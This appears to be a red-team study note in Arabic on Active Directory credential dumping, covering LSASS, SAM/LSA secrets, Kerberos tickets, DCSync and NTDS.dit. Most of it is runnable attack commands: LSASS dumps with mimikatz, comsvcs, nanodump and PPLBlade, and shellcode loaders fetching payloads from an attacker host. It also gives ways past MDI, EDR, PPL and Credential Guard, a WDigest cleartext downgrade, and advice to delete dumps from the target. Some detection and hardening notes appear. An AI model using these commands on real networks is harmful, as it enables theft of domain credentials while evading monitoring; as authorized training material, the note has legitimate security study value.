# 🔑 Active Directory – Credential Dumping

> 📝 نوتة استخراج الـ credentials من الأجهزة والدومين: الـ **LSASS** (وتخطّي MDI/PPL/Credential Guard)، الـ **SAM/LSA Secrets** من غير ما تلمس LSASS، **Service Tickets**، و**DCSync** / **NTDS.dit** من الـ DC. كل تقنية معاها شرح بالعربي، الأدوات (بادج GitHub)، وتقييم **OPSEC**.
> 🔗 **الخطوة اللي بعد كده** (إعادة استخدام اللي استخرجته: Pass-the-Hash / OverPass-the-Hash / Pass-the-Ticket) في نوت [AD-Lateral-Movement](AD-Lateral-Movement.md) — وكمان جدول **أنواع الـ Credentials في AD** (Plaintext/NTLM/Kerberos Keys/Tickets/Certificates وإزاي كل نوع بيتستخدم) موجود هناك في قسم 0.
> ⚠️ للاستخدام في اللابات والاختبارات المصرّح بيها فقط.
> 💡 الرسومات المكتوبة `mermaid`: في Notion دوس على الـ block واختار **Preview**.

## 🔑 مفتاح OPSEC

| الرمز | المعنى |
|---|---|
| 🟢 | هادي — صعب الكشف |
| 🟡 | متوسط — ممكن يتسجّل |
| 🔴 | صاخب — بيتكشف بسهولة (MDI / EDR / SIEM) |

---

# 1️⃣ LSASS — الكنز والأكثر مراقبة

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)
[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSafetyKatz-181717?logo=github)](https://github.com/GhostPack/SafetyKatz)
[![GitHub](https://img.shields.io/badge/GitHub-skelsec%2Fpypykatz-181717?logo=github)](https://github.com/skelsec/pypykatz)

📌 **الفكرة:** الـ **LSA** مسؤول عن الـ authentication على الجهاز، والـ service بتاعته **LSASS**. الـ LSASS بيخزّن credentials بأشكال كتير (NT hash، مفاتيح AES، Kerberos tickets...) لما اليوزر:
- يعمل logon محلي أو **RDP**
- يستخدم **RunAs**
- يشغّل **Windows service** أو **scheduled task / batch job**
- يستخدم أداة إدارة ريموت

```text
mimikatz # privilege::debug
mimikatz # sekurlsa::ekeys              # مفاتيح Kerberos (AES256 / RC4) – اللي محتاجها للـ OPtH
mimikatz # sekurlsa::logonpasswords     # NT hashes + باسوردات clear text لو موجودة (WDigest / services)

SafetyKatz.exe "sekurlsa::ekeys" "exit"            # بيعمل minidump للـ LSASS ويشغّل mimikatz عليه
pypykatz.exe lsa minidump lsass.dmp                # تحليل dump offline على جهازك
```

📌 **الشرح:**
- **SafetyKatz** بيعمل **minidump** للـ LSASS وبعدين يحمّل mimikatz في الذاكرة ويقراه.
- ⚠️ **mimikatz مش بيدعم structures الـ LSASS في Server 2025 و Windows 11** وبيطلّع `ERROR kuhl_m_sekurlsa_acquireLSA ; Logon list`. الحل: اعمل **dump** واقراه **offline** بـ **pypykatz** (بيدعم الـ structures الجديدة: MSV، WDigest، Kerberos، DPAPI).
- من Linux: `impacket-secretsdump` (SAM و LSA و NTDS ريموت).

🕵️ **OPSEC:** 🔴 LSASS هو **أكتر process متراقب** على الويندوز. أي فتح handle عليه أو dump = alert في أي EDR. لو تقدر تاخد اللي محتاجه من مكان تاني (2️⃣) يبقى أحسن.

### dump الـ LSASS من غير mimikatz (comsvcs.dll – LOLBAS)

```powershell
tasklist /FI "IMAGENAME eq lsass.exe"       # هات الـ PID بتاع lsass
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <lsass PID> C:\Users\Public\lsass.dmp full
# بعدين اقرا الـ dump offline على جهازك
pypykatz.exe lsa minidump C:\Users\Public\lsass.dmp
```

📌 **الشرح:** `comsvcs.dll` ملف ويندوز أصلي (LOLBAS) فيه function اسمها `MiniDump` بتعمل dump كامل للـ process ← بتعمل dump للـ LSASS **من غير ما تنزّل mimikatz** على الجهاز، وتقراه بعدين بـ pypykatz. بديل: `rundll32 C:\Dumpert\Outflank-Dumpert.dll,Dump` (لو متاح).

🕵️ **OPSEC:** 🔴 لسه بيفتح handle على LSASS ← EDR بيرصده؛ و `rundll32` بيعمل dump لـ LSASS = سلوك مشبوه معروف.

### dump الـ LSASS تحت الحماية (MDI / PPL / Credential Guard)

[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fnanodump-181717?logo=github)](https://github.com/fortra/nanodump)
[![GitHub](https://img.shields.io/badge/GitHub-tastypepperoni%2FPPLBlade-181717?logo=github)](https://github.com/tastypepperoni/PPLBlade)

📌 **الفكرة:** لما يكون فيه **MDI** (بيكشف تواقيع mimikatz)، أو **PPL** (بيمنع فتح handle للـ LSASS حتى لـ SYSTEM)، أو **Credential Guard** — بتفصل خطوة الـ **dump** عن خطوة الـ **parse**: اعمل dump بأداة مش معروفة التواقيع، وانقل الـ dump لجهازك، واقراه offline. كده mimikatz مايلمسش الـ LSASS الحيّ خالص.

| السيناريو | أداة | الفكرة |
|---|---|---|
| **MDI** بيكشف mimikatz | `minidumpdotnet` / `nanodump` | dump نضيف ← اقراه offline بـ mimikatz/pypykatz |
| **PPL** مفعّل | **PPLBlade** / PPLwindow / WSASS | بيتعامل مع حماية الـ PPL ويعمل dump للـ LSASS |
| **EDR** بيرصد فتح handle | **Mockingjay** (process injection) | بيشغّل الـ dumper جوه process شرعي (مفيش allocation جديد) |

```powershell
# (أ) MDI bypass: dump بأداة .NET مش موقّعة كـ mimikatz ← parse offline
FindLSASSPID.exe                                  # هات الـ PID
minidumpdotnet.exe <lsass PID> dump.dmp          # dump نضيف
#  على جهازك:  mimikatz "sekurlsa::minidump dump.dmp" "sekurlsa::logonPasswords" exit
#  أو:        pypykatz lsa minidump dump.dmp

# (ب) nanodump (بيعمل obfuscation للـ signature ← لازم restore قبل القراءة)
#  على الهدف ينتج nano.dmp  ←  على جهازك:
restore_signature.exe nano.dmp
pypykatz lsa minidump nano.dmp

# (ج) PPLBlade – dump للـ LSASS تحت PPL + تعمية ← فك التعمية offline
#  على الهدف:  PPLBlade.exe --mode dump --name lsass.exe   →  PPLBlade.dmp
#  على جهازك:
python deobfuscate.py --dumpname US-MAILMGMT-lsass.dmp
pypykatz.exe lsa minidump US-MAILMGMT-lsass-decrypted.dmp

# (د) من Linux بـ netexec (كريدنشيال/هاش ← LSA)
nxc smb <target> -u <user> -p <password> --lsa
```

📌 **القاعدة الذهبية:** **dump على الهدف، parse على جهازك.** mimikatz عمره ما يلمس LSASS الحيّ ← بتعدّي تواقير MDI/EDR اللي بتترصد mimikatz نفسه.

---

#### 🅐 ProcDump (موقّع من مايكروسوفت – أبسط حاجة لو مفيش PPL)

```powershell
procdump.exe -accepteula -ma lsass.exe lsass.dmp     # SysInternals (موقّع)
# على جهازك:
pypykatz lsa minidump lsass.dmp
```

📌 `procdump` **موقّع**، فبيعدّي AppLocker/WDAC كتير. بس **مش بيتخطّى PPL**، و MDI/EDR لسه بيرصدوا فتح handle للـ LSASS. كويس كبداية لو الحمايات بسيطة.

#### 🅑 MDI Bypass — `minidumpdotnet` (dump نضيف، parse offline)

```powershell
# على الهدف:
FindLSASSPID.exe                       # → PID بتاع lsass (مثلًا 628)
minidumpdotnet.exe 628 dump.dmp        # minidump بإعادة تنفيذ .NET (مش توقيع MiniDumpWriteDump المعروف)
# انقل dump.dmp لجهازك، وبعدين:
mimikatz.exe
mimikatz # sekurlsa::minidump dump.dmp
mimikatz # sekurlsa::logonPasswords
```

📌 `minidumpdotnet` بيعمل الـ dump بـ reimplementation في .NET ← الـ API call مش بالشكل اللي MDI بيرصده. الـ parsing بـ mimikatz offline على جهازك ← MDI مش شايفه.

#### 🅒 Mockingjay + nanodump (process injection — من غير allocation جديد)

```powershell
# ───── على جهازك (ATTACKER) ─────
# 1) حوّل nanodump لـ shellcode بـ donut (هيعمل dump ويكتبه في nano.dmp)
donut.exe -f 1 -p " -sc -f --write nano.dmp" -i nanodump.x64.exe -o nano.bin
# 2) جهّز حزمة Mockingjay (الـ EXE + DLLs اللي بيحتاجها) وحطّ nano.bin على ويب سيرفرك
Compress-Archive -Path msvcp140.dll,vcruntime140.dll,vcruntime140_1.dll,mockingjay.exe,mscorlib.ni.dll -DestinationPath mockingjay.zip
#    (انقل mockingjay.zip للهدف + حط nano.bin على http://<attacker IP>/)

# ───── على الهدف (TARGET) ─────
tar -xf mockingjay.zip -C Mockingjay
cd Mockingjay
mockingjay.exe <attacker IP> "/nano.bin"      # بيجيب الـ shellcode ويحقنه ← بيطلّع nano.dmp
#    انقل nano.dmp لجهازك

# ───── على جهازك (ATTACKER) ─────
restore_signature.exe nano.dmp                # nanodump بيعمّي الـ MDMP magic ← رجّعه
pypykatz lsa minidump nano.dmp
```

📌 **الشرح:**
- **Mockingjay** بيحقن الـ shellcode في **RWX section موجود أصلًا** جوه DLL شرعي (`msvcp140.dll`) ← **مفيش `VirtualAlloc` ولا تغيير protection** ← بيعدّي الـ EDR اللي بيرصد الـ RWX allocation. عشان كده بتشحن معاه الـ VC++ runtime DLLs.
- **nanodump** هو اللي بيعمل الـ dump فعليًا (شغّال كـ shellcode جوه الـ injection)، وبيعمل **obfuscation** للـ signature بتاعة الـ dump عشان لو اتكتب على القرص مايتعرفش ← **`restore_signature`** بيصلّحه قبل القراءة.
- ⚠️ `donut ... -eh ...` (exit-hooking) اتعلّمت بـ 🛑 — في بعض البيئات بيعمل مشاكل؛ استخدم النسخة من غير `-eh`.

#### 🅓 PPLBlade (تخطّي PPL / LSA Protection)

[![GitHub](https://img.shields.io/badge/GitHub-tastypepperoni%2FPPLBlade-181717?logo=github)](https://github.com/tastypepperoni/PPLBlade)

```powershell
# ───── على جهازك (ATTACKER) ─────
# 1) حوّل PPLBlade لـ shellcode (الأمر بتاعه جوّه: dump للـ lsass)
PPLBlade\donut.exe -a 2 -f 1 -i PPLBlade.exe -b 1 -p "--mode dump --name lsass.exe"   # → loader.bin
#    (-a 2 = amd64، -b 1 = bypass مستوى، النتيجة loader.bin)
# 2) انقل الـ loader للهدف + حط loader.bin على ويب سيرفرك
echo F | xcopy C:\AD\Tools\DonutShellcodeLoader.exe \\<target>\C$\Users\Public\DonutShellcodeLoader.exe

# ───── على الهدف (TARGET) ─────
C:\Users\Public\DonutShellcodeLoader.exe <attacker IP> 8080 loader.bin   # بيجيب loader.bin ويشغّله ← PPLBlade.dmp

# ───── على جهازك (ATTACKER) ─────
echo F | xcopy \\<target>\C$\Users\Public\PPLBlade.dmp C:\AD\Tools\PPLBlade\TARGET-lsass.dmp
python deobfuscate.py --dumpname TARGET-lsass.dmp                 # فك التعمية
pypykatz.exe lsa minidump TARGET-lsass-decrypted.dmp
```

📌 **الشرح:** **PPL (Protected Process Light / RunAsPPL)** بيمنع أي process — حتى SYSTEM — إنه يفتح handle كامل للـ LSASS. **PPLBlade** بيتعامل مع ده (بيستغل driver / technique لرفع المستوى)، بيعمل dump، **بيعمّيه**، ويقدر يرفعه عبر الشبكة بدل ما يكتبه على القرص. فك التعمية بـ `deobfuscate.py` قبل pypykatz. بدائل: **PPLwindow** و **WSASS**.

### إزاي RunAsPPL بيتعدّى فعليًا؟ (المفاهيم اللي بنيت عليها PPLBlade وغيرها)

📌 **قاعدة أولوية الحماية:** كل process محمي (**PP** أو **PPL**) ليه **Signer level**، والقاعدة:
1. **Protected Process (PP)** أقوى من **Protected Process Light (PPL)**.
2. العملية بمستوى Signer **أعلى** تقدر تفتح handle لعملية PPL بمستوى **أقل**.
3. العملية الأقل **مايقدرش** تعكس الاتجاه.
4. حتى PPL بمستوى عالي **مايقدرش** يفتح PP بكامل الصلاحيات.

⚠️ **الحماية مش بديل عن الـ ACL** — كون العملية PPL مابيدّيهاش صلاحيات سحرية؛ لازم الحساب يملك الصلاحية الأصلية أصلًا.

| Process | النوع | Signer Level |
|---|---|---|
| `wininit.exe` | PPL | **WinTcb** (الأعلى) |
| `lsass.exe` | PPL | **Lsa** |
| `MsMpEng.exe` (Defender) | PPL | **Antimalware** (الأقل في المثال) |

📌 **يعني إيه عمليًا:** الترتيب هنا `WinTcb > Lsa > Antimalware`، يعني `wininit.exe` يقدر يوصل لـ LSASS و Defender، و`lsass.exe` يقدر يوصل لـ Defender بس، لكن **Defender مايقدرش يوصل لا لـ LSASS ولا لـ wininit**. مش عيب في Defender ولا في LSASS — دي هرمية مقصودة عشان مكونات الثقة الأعلى تقدر تأدي شغلها.

**3 فئات لتخطّي RunAsPPL** (مفاهيم دفاعية لفهم المخاطر، مش خطوات تشغيلية جاهزة):

| الفئة | الفكرة | مثال |
|---|---|---|
| **Kernel Driver** | حمّل driver موقّع يقدر يعدّل بيانات الـ `EPROCESS` جوه الـ Kernel ويشيل/يغيّر قيمة الحماية | `mimidrv.sys` (مimikatz) |
| **BYOVD** (Bring Your Own Vulnerable Driver) | حمّل driver رسمي وموقّع لكن فيه **ثغرة**، واستغلها للتنفيذ/التعديل جوه الـ Kernel | driver قديم فيه IOCTL خطير بيسمح بالوصول للذاكرة |
| **Handle Duplication** | لاقي process تاني (زي أداة حماية) معاه Handle مفتوح على LSASS بالفعل، وانسخه لعمليتك بـ `DuplicateHandle` بدل ما تفتح Handle جديد | غير مضمونة — "بتشتغل أحيانًا"، عشوائية نسبيًا |

```text
# mimikatz – الطريقة الكلاسيكية (Kernel Driver يعدّل EPROCESS)
mimikatz # !+                                            # يحمّل mimidrv.sys (driver موقّع)
mimikatz # !processprotect /process:lsass.exe /remove    # يشيل علم الحماية من EPROCESS
mimikatz # sekurlsa::logonpasswords                       # دلوقتي LSASS مش محمي
mimikatz # !processprotect /process:lsass.exe /PPL        # (محاولة) رجّع الحماية
```

📌 **الشرح:**
- تحميل الـ driver نفسه **أثر واضح جدًا** (kernel driver load) — أخطر وأصرخ من تشغيل mimikatz وحده، وأي EDR أو Code Integrity logging بيرصده بسهولة.
- ⚠️ لما mimikatz "يرجّع" الحماية بعد كده، **مش بالضرورة بيرجّعها لنفس المستوى الأصلي** (`Lsa-Light`) — ممكن يسيبها على `WinTcb` بدل كده. ده يبان حماية أعلى، بس فعليًا العملية بقت بمستوى مختلف عن تصميمها الأصلي وممكن يسبب آثار جانبية.
- **BYOVD:** التوقيع الرقمي **مايعنيش إن الـ driver آمن** — ممكن يبقى موقّع فعلًا بس قديم أو ضعيف وفيه IOCTL خطير. دفاعيًا: تحديث الـ drivers باستمرار، حظر الـ drivers المعروفة بالضعف (Microsoft vulnerable driver blocklist)، تفعيل **HVCI / Memory Integrity**، **WDAC**، ومراقبة تحميل الـ kernel drivers.
- **Handle Duplication:** مايبدأش بـ `OpenProcess` على LSASS مباشرة — بينسخ Handle موجود بالفعل عند process تاني (غالبًا أداة حماية) بـ `DuplicateHandle`، فبيتجاوز أي مراقبة مركّزة بس على استدعاءات `OpenProcess` على `lsass.exe`. النجاح معتمد على: وجود Handle مناسب، صلاحياته، الوصول للـ process المصدر، وتفاصيل البيئة وإصدار الويندوز.

🕵️ **OPSEC:** 🔴🔴 تحميل أي kernel driver غير قياسي من أوضح وأخطر الـ IOCs (Sysmon **Event 6** "Driver loaded"، Code Integrity Event 3065/3066، EDR kernel-callback hooks).

> 💡 **ليه PPL نفسها بيتقال عليها "حماية Userland"؟** مش إن الـ Kernel مالوش دور — بالعكس هو اللي بيفرض قرار السماح/الرفض. المقصود إن PPL بتحمي العمليات من بعضها **جوه عالم الـ User Mode**. لو المهاجم وصل لتنفيذ تعسفي **جوه الـ Kernel نفسه** (بأي طريقة من التلاتة فوق)، يقدر تقريبًا: يعدّل بيانات العملية، يغيّر مستوى الحماية، يقرا الذاكرة مباشرة، يحمّل drivers تانية، ويتخطى معظم حدود الـ User Mode. عشان كده RunAsPPL لوحدها مش كفاية — لازم طبقات تانية تحمي الـ **Kernel** نفسه: **Secure Boot**، تحديثات النظام والـ Drivers، **HVCI / Memory Integrity**، **WDAC**، حظر الـ drivers الضعيفة، مراقبة تحميل الـ Drivers، **EDR**، **Credential Guard**، وتقليل صلاحيات المستخدمين.

#### 🅔 من Linux (netexec)

```bash
nxc smb <target> -u <user> -p <password> --lsa      # أو -H <hash>
nxc smb <subnet> -u <user> -p <password> --sam       # SAM المحلي
```

🕵️ **OPSEC:** 🔴 كل الطرق دي بتفتح handle للـ LSASS في لحظة ما = ممكن يترصد؛ ميزتها إنها بتعدّي **تواقيع mimikatz** و **PPL** تحديدًا. **اقرأ الـ dump offline دايمًا**، وامسح الـ `.dmp` من الهدف بعد ما تنقله.

🛡️ **الكشف:** Sysmon **Event 10** (ProcessAccess على lsass.exe بـ GrantedAccess زي `0x1010`/`0x1410`)، و MDI "Suspected DCSync/credential theft"، و إنشاء ملفات `.dmp` كبيرة.

### مرجع أوامر Mimikatz سريع

| الأمر | بيجيب إيه |
|---|---|
| `privilege::debug` | لازم الأول (SeDebugPrivilege) |
| `token::elevate` | ارفع لـ SYSTEM (للـ SAM / SECURITY) |
| `sekurlsa::logonpasswords` | NT hashes + باسوردات clear text (WDigest) |
| `sekurlsa::ekeys` | مفاتيح Kerberos (AES256 / RC4) ← للـ OPtH |
| `sekurlsa::tickets` | تذاكر Kerberos في الذاكرة |
| `sekurlsa::tspkg` | credentials جلسات RDP / Terminal Services |
| `sekurlsa::dpapi` | الـ DPAPI master keys المخزّنة في الذاكرة |
| `sekurlsa::minidump C:\lsass.dmp` | اقرا dump بدل الذاكرة الحيّة |
| `kerberos::list /dump` | اعرض + dump تذاكر Kerberos |
| `kerberos::ptt file.kirbi` | Pass-the-Ticket |
| `lsadump::sam` / `lsadump::secrets` | hashes محليين / LSA secrets |
| `lsadump::lsa /inject` | حقن في LSASS وdump credentials الـ DC |
| `lsadump::dcsync /user:krbtgt` | DCSync (قسم 5️⃣) |
| `vault::list` | credentials الـ Windows Vault |
| `ts::sessions` | جلسات RDP / TS الموجودة |

📌 **الشرح:** نفس الأوامر بتشتغل في **SafetyKatz** / **SharpKatz** (`SharpKatz.exe --Command ekeys`) و **Invoke-Mimikatz** (`Invoke-Mimikatz -Command '"sekurlsa::ekeys"'`). نفّذ function محمّلة محليًا على أجهزة كتير: `Invoke-Command -ScriptBlock ${function:Invoke-Mimikatz} -ComputerName (Get-Content servers.txt)`.

---

# 2️⃣ Credentials من غير ما تلمس LSASS

| المكان | فيه إيه | إزاي |
|---|---|---|
| **SAM hive** (Registry) | hashes اليوزرز **المحليين** | `lsadump::sam` |
| **LSA Secrets** (`HKLM\SECURITY\Policy\Secrets`) | باسوردات **حسابات الخدمات** clear text، **Domain Cached Credentials**، باسورد حساب الجهاز | `lsadump::secrets` (محتاج SYSTEM) |
| **DPAPI** (Disk) | Credential Manager / Vault، شهادات، Azure tokens، KeePass | نوتة **Windows-Local-PrivEsc** (قسم DPAPI) |
| **المتصفحات** | باسوردات و cookies | نوتة **Windows-Local-PrivEsc** (Browser) |
| **تخزين مش آمن** | shares، ملفات، console history | `Get-Content (Get-PSReadlineOption).HistorySavePath` |
| **Social Engineering** | phishing، consent grant | — |

```text
SafetyKatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" "exit"
SafetyKatz.exe "privilege::debug" "token::elevate" "lsadump::sam" "exit"
```

📌 **الشرح:** `token::elevate` بيخليك **SYSTEM** (لازم عشان مفاتيح الـ SECURITY hive). لو حساب دومين شغّال كـ **service** على الجهاز، باسورده بيبقى في LSA Secrets **clear text**.

🕵️ **OPSEC:** 🟡 أهدى من LSASS بس قراءة الـ SECURITY/SAM hives بتتراقب برضه.

### حفظ الـ hives + قراءتها offline (من غير أي أداة هجوم)

```powershell
# على الهدف (SYSTEM / admin) – أوامر reg عادية موقّعة
reg save HKLM\SAM     C:\Users\Public\sam.save
reg save HKLM\SYSTEM  C:\Users\Public\system.save
reg save HKLM\SECURITY C:\Users\Public\security.save
# انقلهم لجهازك واقراهم offline:
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
```

📌 **الشرح:** `reg save` أداة ويندوز أصلية ← بتاخد نسخة من الـ hives من غير ما تلمس LSASS ولا تنزّل mimikatz. `secretsdump LOCAL` بيطلّع hashes اليوزرز المحليين + LSA secrets + Cached Domain Credentials offline. 🟡 أهدى بكتير من dump الـ LSASS.

### إجبار الـ cleartext (WDigest downgrade)

```powershell
# خلّي أي logon جديد يسيب الباسورد clear text في الذاكرة (محتاج أدمن + logon بعد كده)
reg add "HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest" /v UseLogonCredential /t REG_DWORD /d 1 /f
```

📌 **الشرح:** من Windows 8.1 / Server 2012 R2 مايكروسوفت وقفت تخزين باسورد WDigest clear text. لو ضبطت `UseLogonCredential = 1` ← أول ما يعمل يوزر logon تاني، باسورده بيرجع يتخزّن **clear text** في LSASS ← `sekurlsa::logonpasswords` هيجيبه. 🔴 بتستنى logon، وبتعدّل registry حساس.

### Harvesters متعددة المصادر

```powershell
lazagne.exe all                      # باسوردات من المتصفحات، Wi-Fi، RDP، mail، DBs...
Invoke-SessionGopher -Thorough       # creds محفوظة لـ PuTTY / WinSCP / RDP / FileZilla
```

📌 **الشرح:** **LaZagne** بيجمع credentials من عشرات المصادر على الجهاز مرة واحدة. **SessionGopher** متخصص في أدوات الـ remote access المحفوظة. مفيدين على jump boxes و أجهزة الأدمنز.

---

# 3️⃣ Credential Guard 🛡️

📌 **الفكرة:** من Windows 10 / Server 2016. بيحمي **NTLM hashes** و **Kerberos TGTs** والـ domain credentials ← الـ LSASS dump بيطلع **فاضي** للحاجات دي.

✅ **بس مش بيحمي:**
- **Service Tickets** (TGS) ← تقدر تعمل dump ليها وتستخدمها (4️⃣)
- **DPAPI-protected credentials**
- **LSA Secrets**
- **Browser credentials / cookies** ... وحاجات تانية

```powershell
# هل Credential Guard شغّال؟ (1 = Credential Guard ضمن SecurityServicesRunning)
(Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).SecurityServicesRunning
# مقفول بـ UEFI lock ولا لأ؟ (0x2 = من غير UEFI lock – الافتراضي)
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v LsaCfgFlags
```

📌 **ملاحظة من الكورس:** التفعيل الافتراضي **من غير UEFI lock**، فأدمن على الجهاز يقدر يقفله من الـ registry ويعمل **reboot**. ده **صاخب جدًا** (reboot + تعديل إعدادات أمان) ونادرًا ما يكون مقبول في engagement حقيقي — الأفضل تستغل الحاجات اللي Credential Guard مش بيحميها. أوامر التعطيل الكاملة (`LsaCfgFlags`) في نوتة **Operational Tips** قسم 6.3.

📌 **تخطّي من غير reboot (أدوات):** فيه أدوات بتعمل **patch للـ LSASS في الذاكرة** عشان ترجّع caching الـ cleartext credentials من غير ما تقفل Credential Guard ولا تعمل reboot — [BypassCredGuard](https://github.com/wh0amitz/BypassCredGuard) و [NativeBypassCredGuard](https://github.com/ricardojoserf/NativeBypassCredGuard). بتعدّل `WDigest`/`UseLogonCredential` في ذاكرة الـ LSASS ← بعدها أي logon جديد بيسيب credentials تتقرأ. 🔴 patch للـ LSASS = مراقَب بشدة.

## ليه `Rubeus tgtdeleg` بيفشل مع Credential Guard؟

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

📌 **الفكرة:** `tgtdeleg` بيجيب TGT قابل للاستخدام لليوزر الحالي **من غير admin ومن غير password**. بس هو معتمد على **Unconstrained Delegation**، والـ Credential Guard بيمنعها من جهة الـ client.

**بيشتغل إزاي؟**
1. يطلب من Windows (عن طريق SSPI) يعمل authentication مع delegation لخدمة على جهاز عليه Unconstrained Delegation. الافتراضي في كود Rubeus هو `cifs` على الـ DC.
2. Windows يجيب **forwarded TGT** ويحطه متشفّر جوه الـ **AP-REQ**، كأنه هيبعته للخدمة.
3. Rubeus ياخد الـ AP-REQ محليًا، من غير ما يبعته.
4. يجيب الـ session key بتاع الـ service ticket من الـ cache، ويفك بيه التشفير ويطلّع الـ TGT.

**الـ Credential Guard بيكسره في الخطوة 2:**
- الـ session key بتاع الـ TGT محمي جوه **LSAIso**، وهي process معزولة بالـ virtualization، وحتى SYSTEM مايقدرش يقرا منها.
- الـ forwarded TGT لازم يتبعت ومعاه الـ session key بتاعه، يعني الـ key هيخرج بره العزل. ومايكروسوفت موثّقة إن Credential Guard بيمنع الـ Unconstrained Delegation في Kerberos خالص.
- النتيجة: الـ AP-REQ بيطلع من غير TGT جواه، ومفيش حاجة Rubeus يستخرجها.

**إيه اللي بيقف وإيه اللي بيشتغل؟**

| الـ technique | مع Credential Guard | ملاحظة |
|---|---|---|
| `tgtdeleg` | ❌ | وكمان أي أمر بيعتمد عليه: `diamond /tgtdeleg` و `kerberoast /usetgtdeleg` و `kerberoast /rc4opsec` |
| dump للـ TGT من LSASS | ❌ | التذكرة ممكن تطلع، بس الـ session key مش هينفع تستخدمه |
| NT hashes بتاعة يوزرز الدومين من LSASS | ❌ | الاستثناء: credentials اليوزر كتبها بنفسه لـ NTLM authentication مش محمية |
| `asktgt` بـ password أو hash معاك | ✅ | Rubeus بيكلّم الـ KDC بنفسه، فالـ session key بيرجعله هو ومش بيعدّي على LSAIso |
| `kerberoast` العادي | ✅ | بيطلب service tickets عادية |
| Service tickets من الـ cache | ✅ | مش محمية (4️⃣). من غير admin بتشوف تذاكر الـ session بتاعتك بس |
| SAM hashes | ✅ | مش محمية، بس محتاجة admin |

**البديل لو معاك password أو key الحساب:** مش محتاج `tgtdeleg` أصلًا.

```powershell
Rubeus.exe asktgt /user:<USER> /password:<PASSWORD> /domain:<DOMAIN> /nowrap
Rubeus.exe asktgt /user:<USER> /aes256:<AES256_KEY> /domain:<DOMAIN> /nowrap
```

**اتأكد إن ده السبب فعلًا:**

```powershell
# True = Credential Guard شغّال
(Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).SecurityServicesRunning -contains 1
```

📌 **الشرح:** `SecurityServicesRunning` ممكن يرجّع أكتر من رقم، والـ **1** هو Credential Guard. وهو **شغّال افتراضيًا** من Windows 11 22H2 و Server 2025 على الأجهزة اللي في الدومين (غير الـ DCs) لو الجهاز والـ license مناسبين.

**لو طلع False، `tgtdeleg` ممكن يفشل برضه لأن:**
- اليوزر عضو في **Protected Users**.
- الحساب عليه **"Account is sensitive and cannot be delegated"**.
- الـ target مش عليه Unconstrained Delegation. جرّب `/target:<SPN>` لخدمة عليها.
- الـ shell مفيهوش TGT أصلًا، زي WinRM بـ Network logon. اتأكد بـ `klist`.

🕵️ **OPSEC:** 🟢 `tgtdeleg` نفسه مش بيلمس LSASS memory، وبيطلب تذاكر عن طريق Windows. 🟡 `asktgt` بيكلّم الـ KDC على port 88 من process غير `lsass.exe`، وده بيتكشف. استخدم `/aes256` بدل RC4 لو معاك الـ key.

---

# 4️⃣ Service Tickets (حتى مع Credential Guard)

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

```powershell
Rubeus.exe triage                                              # كل التذاكر على الجهاز: LUID، يوزر، خدمة، انتهاء
Rubeus.exe dump /luid:0x592f5 /nowrap                          # dump تذاكر session معيّنة
Rubeus.exe dump /luid:0x11e8f942 /service:LDAP /nowrap         # تذاكر LDAP بس
Rubeus.exe asktgs /service:LDAP/eu-dc.eu.local/eu.local /luid:0x11151897 /nowrap   # اطلب TGS جديد بـ TGT الـ session دي
Rubeus.exe ptt /ticket:<base64>                                # Pass-the-Ticket في الـ session بتاعتك
```

📌 **الشرح:** `triage` ← تختار الـ **LUID** بتاع اليوزر المهم ← `dump` ← `ptt` عندك. `asktgs /luid:` بيستخدم الـ TGT اللي في الـ session دي (من غير ما تطلّعه) عشان يطلب TGS لخدمة إنت عايزها.

---

# 5️⃣ DCSync — credentials من الـ DC من غير ما تنفّذ عليه

[![GitHub](https://img.shields.io/badge/GitHub-MichaelGrafnetter%2FDSInternals-181717?logo=github)](https://github.com/MichaelGrafnetter/DSInternals)

![DCSync – طلب replication من الـ DC](images/diag-dcsync.png)
*(1) DRSUAPI bind ← (2) `DsGetNCChanges` لحساب واحد (krbtgt) أو للكل ← (3) الـ DC بيتأكد من صلاحيات `Get-Changes` + `Get-Changes-All` ← (4) NT hash و AES keys ← Golden Ticket / PtH / OPtH. مفيش أي كود بيتنفذ على الـ DC.*

```powershell
SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"

Import-Module C:\AD\Tools\DSInternals.psd1
Get-ADReplAccount -SamAccountName administrator -Server us-dc
```

📌 **الشرح:** بتتظاهر إنك **DC** وبتطلب replication لبيانات حساب معيّن (بروتوكول **MS-DRSR**) ← بيرجعلك الـ hashes والمفاتيح **من غير أي code execution على الـ DC**. افتراضيًا محتاج **Domain Admins** أو **Enterprise Admins** أو **Domain Controllers** (أو أي حد معاه صلاحيات Replication — شوف نوتة Persistence).

🕵️ **OPSEC:** 🔴 MDI بيكشف DCSync من حساب أو IP **مش DC**.

## بديل DCSync: استخراج NTDS.dit من على الـ DC

📌 **الفكرة:** لو إنت أدمن **على الـ DC** نفسه، تقدر تاخد نسخة من قاعدة بيانات الدومين كلها (**`NTDS.dit`**) + الـ `SYSTEM` hive ← تطلّع **كل الهاشات** offline. بديل عن DCSync لو DCSync متراقب (مفيش DRSUAPI traffic من جهاز غريب).

```powershell
# (أ) ntdsutil IFM – بيعمل snapshot نضيف لـ NTDS + SYSTEM في فولدر
ntdsutil "ac i ntds" "ifm" "create full C:\Users\Public\ifm" q q

# (ب) VSS يدوي – اعمل shadow copy وانسخ منه (NTDS متقفول وهو شغّال)
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN\Windows\NTDS\NTDS.dit C:\Users\Public\ntds.dit
reg save HKLM\SYSTEM C:\Users\Public\system.save
vssadmin delete shadows /for=C: /quiet

# على جهازك – استخرج كل الهاشات offline
impacket-secretsdump -ntds ntds.dit -system system.save LOCAL
```

